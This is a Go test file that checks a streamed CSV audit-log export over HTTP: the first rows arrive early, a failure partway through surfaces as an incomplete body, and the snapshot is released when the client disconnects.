func TestAuditExportDeliversTheFirstRowWhileTheStoreIsStillWorking(t *testing.T) {
	release := make(chan struct{})
	var once sync.Once
	unblock := func() { once.Do(func() { close(release) }) }
	export := newScriptedExport(func(yield func(control.AuditLog, error) bool) {
		if !yield(scriptedEntry(0), nil) {
			return
		}
		<-release
		yield(scriptedEntry(1), nil)
	})
	server, token := serveScripted(t, export)
	t.Cleanup(unblock)
	response, err := exportOver(t, server, token)
	if err != nil {
		t.Fatalf("expected the response to begin while the store was blocked: %v", err)
	}
	defer response.Body.Close()
	prefix := make([]byte, len(strings.Join(auditCSVHeader, ","))+len("\n")+len("aud_00000"))
	if _, err := io.ReadFull(response.Body, prefix); err != nil || !strings.HasPrefix(string(prefix), "id,created_at,") || !strings.HasSuffix(string(prefix), "aud_00000") {
		t.Fatalf("expected the header row and the start of the first row, got %q (%v)", prefix, err)
	}
	unblock()
	rest, err := io.ReadAll(response.Body)
	if err != nil || !strings.Contains(string(rest), "aud_00001") {
		t.Fatalf("expected the second row after the release, got %q (%v)", rest, err)
	}
	export.assertReleased(t, "after the file was complete")
}

// A failure after the file has begun cannot change the status, so the client
// of an ordinary Go HTTP client sees the body end short: an error, not a
// quietly complete-looking file.
func TestAuditExportThatFailsMidwayIsAnIncompleteBodyToAnOrdinaryClient(t *testing.T) {
	export := newScriptedExport(func(yield func(control.AuditLog, error) bool) {
		for i := range 20 {
			if !yield(scriptedEntry(i), nil) {
				return
			}
		}
		yield(control.AuditLog{}, errors.New("the snapshot is gone"))
	})
	server, token := serveScripted(t, export)
	response, err := exportOver(t, server, token)
	if err != nil {
		t.Fatal(err)
	}
	defer response.Body.Close()
	body, err := io.ReadAll(response.Body)
	if err == nil || !errors.Is(err, io.ErrUnexpectedEOF) {
		t.Fatalf("expected the body to end with an unexpected EOF, got %v after %d bytes", err, len(body))
	}
	if !bytes.Contains(body, []byte("aud_00000")) {
		t.Fatalf("expected the rows sent before the failure, got %q", body)
	}
	export.assertReleased(t, "after the snapshot failed")
}

// A client that stops reading must not hold the snapshot: once its connection
// is gone the stream stops and the export is released.
func TestAuditExportIsReleasedWhenTheClientGoesAway(t *testing.T) {
	export := newScriptedExport(func(yield func(control.AuditLog, error) bool) {
		for i := 0; ; i++ {
			if !yield(scriptedEntry(i), nil) {
				return
			}
		}
	})
	server, token := serveScripted(t, export)
	response, err := exportOver(t, server, token)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := io.ReadFull(response.Body, make([]byte, 256)); err != nil {
		t.Fatal(err)
	}
	response.Body.Close()
	server.CloseClientConnections()
	export.assertReleased(t, "after the client disconnected")
}
